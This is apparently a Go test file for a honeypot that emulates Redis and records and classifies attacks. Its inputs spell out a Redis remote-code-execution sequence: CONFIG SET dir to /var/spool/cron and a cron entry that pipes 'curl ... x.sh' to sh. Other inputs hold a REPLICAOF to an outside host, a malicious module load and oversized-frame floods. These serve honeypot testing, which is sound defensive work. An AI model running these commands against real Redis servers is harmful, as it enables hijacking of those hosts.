package service

import (
	"context"
	"fmt"
	"io"
	"net"
	"runtime"
	"strings"
	"testing"
	"time"
)

func resp(args ...string) string {
	var b strings.Builder
	fmt.Fprintf(&b, "*%d\r\n", len(args))
	for _, a := range args {
		fmt.Fprintf(&b, "$%d\r\n%s\r\n", len(a), a)
	}
	return b.String()
}

// redisRun writes everything up front like a pipelining bot, half-closes and
// returns what the persona said and the finished session.
func redisRun(t *testing.T, input string) (string, *Session) {
	t.Helper()
	l, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	done := make(chan *Session, 1)
	go func() {
		defer l.Close()
		c, err := l.Accept()
		if err != nil {
			done <- nil
			return
		}
		done <- Serve(context.Background(), "redis", c, 6379)
	}()
	c, err := net.Dial("tcp4", l.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(10 * time.Second))
	go func() {
		io.WriteString(c, input)
		c.(*net.TCPConn).CloseWrite()
	}()
	out, _ := io.ReadAll(c)
	select {
	case s := <-done:
		if s == nil {
			t.Fatal("no session (persona missing?)")
		}
		return string(out), s
	case <-time.After(10 * time.Second):
		t.Fatal("redis session still running")
	}
	return "", nil
}

func TestRedisCronPlantCaptured(t *testing.T) {
	cron := "\n\n*/1 * * * * curl -s http://203.0.113.7/x.sh|sh\n\n"
	out, s := redisRun(t,
		resp("CONFIG", "SET", "dir", "/var/spool/cron")+
			resp("CONFIG", "SET", "dbfilename", "root")+
			resp("SET", "x", cron)+
			resp("SAVE")+
			resp("QUIT"))
	if n := strings.Count(out, "+OK\r\n"); n != 5 {
		t.Fatalf("+OK count %d in %q", n, out)
	}
	var got []byte
	for _, f := range s.files {
		if f.name == "root" {
			got = f.data
		}
	}
	if !strings.Contains(string(got), "curl -s http://203.0.113.7/x.sh|sh") {
		t.Fatalf("planted file not captured: %+v", s.files)
	}
	if s.attackType != "redis_rce" {
		t.Fatalf("attack type %q", s.attackType)
	}
}

func TestRedisReplicaofRecordedNotDialed(t *testing.T) {
	trap, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer trap.Close()
	dialed := make(chan struct{}, 1)
	go func() {
		if c, err := trap.Accept(); err == nil {
			c.Close()
			dialed <- struct{}{}
		}
	}()
	_, port, _ := net.SplitHostPort(trap.Addr().String())
	out, s := redisRun(t,
		resp("SLAVEOF", "127.0.0.1", port)+
			resp("REPLICAOF", "203.0.113.9", "6379")+
			resp("MODULE", "LOAD", "/tmp/exp.so"))
	if !strings.HasPrefix(out, "+OK\r\n+OK\r\n-ERR Error loading the extension") {
		t.Fatalf("replies %q", out)
	}
	d := s.Destinations()
	if len(d) != 2 || d[0] != "127.0.0.1:"+port || d[1] != "203.0.113.9:6379" {
		t.Fatalf("destinations %v", d)
	}
	if s.attackType != "redis_rce" {
		t.Fatalf("attack type %q", s.attackType)
	}
	select {
	case <-dialed:
		t.Fatal("emulator dialled the replication master")
	case <-time.After(300 * time.Millisecond):
	}
}

func TestRedisInlineCommands(t *testing.T) {
	out, s := redisRun(t, "PING\r\nSET a \"hello world\"\r\nGET a\r\nCONFIG GET dir\r\nINFO\r\nFOO bar\r\nAUTH hunter2\r\n\r\n")
	for _, want := range []string{
		"+PONG\r\n", "$11\r\nhello world\r\n", "*2\r\n$3\r\ndir\r\n$", "redis_version:6.2.14",
		"os:Linux", "# Server", "# Keyspace", "-ERR unknown command `FOO`",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in %q", want, out)
		}
	}
	if strings.Contains(strings.ToLower(out), "tarpit") {
		t.Fatal("reply names the product")
	}
	if s.attackType != "redis_probe" {
		t.Fatalf("attack type %q", s.attackType)
	}
	if s.LoginAttempts() != 1 || s.creds[0].Password != "hunter2" {
		t.Fatalf("creds %+v", s.creds)
	}
}

func TestRedisHostileFraming(t *testing.T) {
	for name, in := range map[string]string{
		"array count": "*1000000\r\n",
		"bulk length": "*1\r\n$99999999999\r\n",
		"negative":    "*1\r\n$-5\r\n",
		"bad bulk":    "*1\r\n$3\r\nabcde",
		"http":        "POST / HTTP/1.1\r\nHost: x\r\n\r\n",
	} {
		out, _ := redisRun(t, in)
		if !strings.HasPrefix(out, "-ERR") {
			t.Errorf("%s: reply %q", name, out)
		}
	}
}

func TestRedisFloodBounded(t *testing.T) {
	var ms0, ms1 runtime.MemStats
	// A declared 8 MiB bulk followed by a few bytes must not allocate 8 MiB.
	runtime.GC()
	runtime.ReadMemStats(&ms0)
	_, _ = redisRun(t, "*1\r\n$8388608\r\n"+strings.Repeat("A", 100))
	runtime.ReadMemStats(&ms1)
	if d := ms1.TotalAlloc - ms0.TotalAlloc; d > 2<<20 {
		t.Fatalf("declared-length allocation %d bytes", d)
	}

	runtime.ReadMemStats(&ms0)
	flood := strings.Repeat(resp("PING"), (8<<20)/len(resp("PING"))+10)
	out, s := redisRun(t, flood)
	runtime.ReadMemStats(&ms1)
	if !strings.HasPrefix(out, "+PONG\r\n") {
		t.Fatalf("flood reply %.20q", out)
	}
	if len(s.commands) > 1100 {
		t.Fatalf("recorded %d commands", len(s.commands))
	}
	if d := ms1.TotalAlloc - ms0.TotalAlloc; d > 160<<20 {
		t.Fatalf("flood allocated %d bytes", d)
	}
}

func TestRedisSaveClassification(t *testing.T) {
	for name, tc := range map[string]struct {
		in, typ, reply string
	}{
		"dir then save, empty keyspace": {resp("CONFIG", "SET", "dir", "/var/spool/cron") + resp("SAVE"), "redis_rce", "+OK\r\n+OK\r\n"},
		"dir then bgsave":               {resp("CONFIG", "SET", "dir", "/root/.ssh") + resp("BGSAVE"), "redis_rce", "+OK\r\n+Background saving started\r\n"},
		"dbfilename only then save":     {resp("CONFIG", "SET", "dbfilename", "root") + resp("SAVE"), "redis_probe", "+OK\r\n+OK\r\n"},
		"plain save":                    {resp("SAVE") + resp("BGSAVE"), "redis_probe", "+OK\r\n+Background saving started\r\n"},
	} {
		out, s := redisRun(t, tc.in)
		if s.attackType != tc.typ || out != tc.reply {
			t.Errorf("%s: type %q reply %q", name, s.attackType, out)
		}
	}
}
